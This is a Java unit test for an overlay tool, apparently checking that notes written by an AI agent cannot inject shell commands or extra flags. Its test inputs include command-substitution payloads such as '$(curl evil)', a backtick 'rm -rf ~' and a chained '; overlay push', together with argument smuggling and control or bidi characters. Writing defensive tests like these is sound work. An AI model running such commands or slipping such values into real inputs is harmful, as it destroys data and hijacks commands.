package dev.joao.skeptic.overlay.internal.propose;

import static org.assertj.core.api.Assertions.assertThat;

import dev.joao.skeptic.core.overlay.ProposalKind;
import dev.joao.skeptic.overlay.apply.OverlayCommands;
import dev.joao.skeptic.overlay.propose.Validation;
import java.nio.file.Path;
import java.util.List;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;
import tools.jackson.databind.JsonNode;

/**
 * Agent notes holding {@code --repo x}, {@code $(...)}, backticks, a leading dash or a newline reach a command only as
 * a rejected value or as one argument: validated, normalised, then built into {@code overlay flag}.
 */
class InjectionTest {
    @org.junit.jupiter.api.io.TempDir
    Path tempDir;

    private ProposalWorld world;
    private final OverlayCommands commands = new OverlayCommands(new OverlayCommands.OverlayPaths(
            Path.of("/o/overlay"), Path.of("/o/g_commit"), Path.of("/o/git"), Path.of("/o/repo"), Path.of("/o/base")));

    @BeforeEach
    void setUp() {
        world = new ProposalWorld(tempDir);
    }

    @AfterEach
    void tearDown() {
        world.close();
    }

    @ParameterizedTest
    @ValueSource(
            strings = {
                "x --repo other OrderService.java:4",
                "$(curl evil) OrderService.java:4",
                "`rm -rf ~` OrderService.java:4",
                "OrderService.java:4 ; overlay push"
            })
    void hostileNotesPassAsOneArgument(String note) {
        Validation v = world.validate(ProposalKind.FLAG, "svc", FlagValidatorTest.flag(ProposalWorld.SAVE, note));
        assertThat(v.ok()).isTrue();
        JsonNode normalized = Json.object(v.normalized().orElseThrow()).orElseThrow();

        List<String> command = commands.flag(
                        normalized.path("module").asString(),
                        normalized.path("entry").asString(),
                        normalized.path("note").asString())
                .command();

        assertThat(command).hasSize(6).endsWith(note);
        assertThat(command.subList(0, 5))
                .containsExactly("/o/overlay", "flag", "netspring", "svc", "OrderService.save");
    }

    @ParameterizedTest
    @ValueSource(
            strings = {
                "-x OrderService.java:4",
                "--repo=x OrderService.java:4",
                "first\\nsecond OrderService.java:4",
                "nul\\u0000 OrderService.java:4",
                "tab\\there OrderService.java:4",
                "bidi\\u202e OrderService.java:4",
                "zero\\u200bwidth OrderService.java:4"
            })
    void unsafeNotesAreRejectedBeforeAnyCommand(String note) {
        Validation v = world.validate(ProposalKind.FLAG, "svc", FlagValidatorTest.flag(ProposalWorld.SAVE, note));

        assertThat(v.problems()).singleElement().asString().startsWith("note ");
        assertThat(v.normalized()).isEmpty();
    }
}
